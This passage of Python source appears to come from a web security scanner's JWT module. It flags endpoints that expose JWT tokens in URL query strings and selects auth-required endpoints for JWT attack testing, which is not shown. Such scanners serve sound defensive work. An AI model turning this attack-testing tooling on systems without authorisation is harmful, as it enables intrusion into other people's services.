    # ------------------------------------------------------------------

    def _check_token_in_url(
        self, endpoints: list[DiscoveredEndpoint]
    ) -> list[DeepFinding]:
        """Check if any discovered endpoints have JWT tokens in query strings.

        JWT tokens in URLs are logged in server access logs, browser history,
        and referrer headers, making them vulnerable to leakage.
        """
        findings: list[DeepFinding] = []
        seen_urls: set[str] = set()

        for endpoint in endpoints:
            url = endpoint.url
            if url in seen_urls:
                continue
            seen_urls.add(url)

            match = re.search(JWTAttackConfig.JWT_URL_PATTERN, url)
            if match:
                findings.append(
                    DeepFinding(
                        source=FindingSource.DAST_URL,
                        category=FindingCategory.AUTH_WEAKNESS,
                        severity=SeverityLevel.MEDIUM,
                        title=JWTAttackConfig.TITLE_TOKEN_IN_URL,
                        description=JWTAttackConfig.DESC_TOKEN_IN_URL.format(
                            url=url,
                        ),
                        technical_detail=(
                            f"JWT token found in query string of URL: {url}\n"
                            f"Matched parameter pattern: {match.group(0)[:50]}"
                        ),
                        evidence=f"JWT token in URL query string: {url[:100]}",
                        confidence=JWTAttackConfig.CONFIDENCE_TOKEN_IN_URL,
                        scanner_name=self.scanner_name,
                        endpoint_url=url,
                        http_method=endpoint.method.value,
                    )
                )

        return findings

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------

    @staticmethod
    def _pick_test_endpoint(endpoints: list[DiscoveredEndpoint]) -> str | None:
        """Pick a suitable endpoint for JWT testing (prefers auth-required)."""
        for ep in endpoints:
            if ep.requires_auth:
                return ep.url
        # Fall back to first endpoint if any
        return endpoints[0].url if endpoints else None

    @staticmethod
    def _extract_base_url(url: str) -> str | None:
        """Extract the base URL (scheme + host) from a full URL."""
        try:
            from urllib.parse import urlparse
            parsed = urlparse(url)
            if parsed.scheme and parsed.netloc:
                return f"{parsed.scheme}://{parsed.netloc}"
        except Exception:
            pass
        return None
